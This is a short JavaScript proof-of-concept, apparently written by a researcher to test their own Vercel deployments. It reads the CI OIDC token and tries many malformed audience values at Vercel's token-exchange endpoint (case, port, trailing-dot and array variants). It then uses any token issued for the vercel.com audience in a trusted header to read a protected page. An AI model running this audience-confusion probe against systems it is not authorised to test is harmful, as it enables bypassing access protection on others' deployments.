// Researcher's own test on own repositories and own deployments. Prints status codes and one
// known marker text, never a token.
const MARK = "content of the newcomer repository, yb-a402";
const SITES = { "older production": ["yb-a117-edqvzww48-yogbrain.vercel.app", "/newcomer.txt"], "production": ["yb-a117-ct0prfxex-yogbrain.vercel.app", "/newcomer.txt"], "preview of pull request 4": ["yb-a117-eykzu24c6-yogbrain.vercel.app", "/"], "another repository": ["yb-a150-gitread-ix192429d-yogbrain.vercel.app", "/"] };
const PRODUCTION = "yb-a117-ct0prfxex-yogbrain.vercel.app";
async function look(name, host, path, headers) {
  try {
    const r = await fetch("https://" + host + path, { redirect: "manual", headers: headers || {} });
    const b = await r.text();
    console.log(name, "|", r.status, "| marker", b.includes(MARK) || b.includes("a528 page built"), "| length", b.length, "|", r.headers.get("x-vercel-error") || "");
  } catch (e) { console.log(name, "| failed", e.cause ? e.cause.code : e.message); }
}
const t = process.env.VERCEL_OIDC_TOKEN || "";
const H = "x-vercel-trusted-oidc-idp-token";
const claims = (x) => JSON.parse(Buffer.from(x.split(".")[1], "base64url").toString());
const all = async (label, tok) => { for (const [n, [h, p]] of Object.entries(SITES)) await look("  " + label + " | " + n, h, p, tok ? { [H]: tok } : {}); };
(async () => {
  const c = t ? claims(t) : {};
  console.log("hello | token length", t.length, "| iss", c.iss, "| ref", c.ref, "| repository_id", c.repository_id, "| claim names", Object.keys(c).join(","));
  await all("no token");
  // which audiences does the exchange give out? prints status and the audience, never a token
  const list = ["https://a528.example", "https://vercel.com", "https://vercel.com/", "https://VERCEL.com", "HTTPS://vercel.com", " https://vercel.com", "https://vercel.com ", "https://vercel.com.", "https://vercel.com:443", "https://vercel.com#a", "https:/vercel.com", "vercel.com", ["https://vercel.com"], ["https://a528.example", "https://vercel.com"], "https://a528.example,https://vercel.com", "https://a528.example https://vercel.com"];
  let best = null;
  for (const aud of list) {
    const r = await fetch("https://oidc.vercel.com/~token", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ token: t, aud }) });
    const j = await r.json().catch(() => ({}));
    const got = j.token ? claims(j.token).aud : null;
    console.log("exchange", JSON.stringify(aud), "|", r.status, "|", j.token ? "given, audience " + JSON.stringify(got) : JSON.stringify(j.error || j.message || "").slice(0, 160));
    if (!j.token) continue;
    const exact = [].concat(got).includes("https://vercel.com");
    if (exact || (!best && [].concat(got).some((x) => /vercel\.com/i.test(String(x))))) best = { token: j.token, exact, got };
    if (exact) break;
  }
  // at most one read, of one own page
  if (!best) return console.log("no token with a vercel.com audience, so no read");
  console.log("token length", best.token.length, "| audience", JSON.stringify(best.got), "| exactly https://vercel.com:", best.exact);
  await look("one read, own production page", PRODUCTION, "/newcomer.txt", { [H]: best.token });
})();
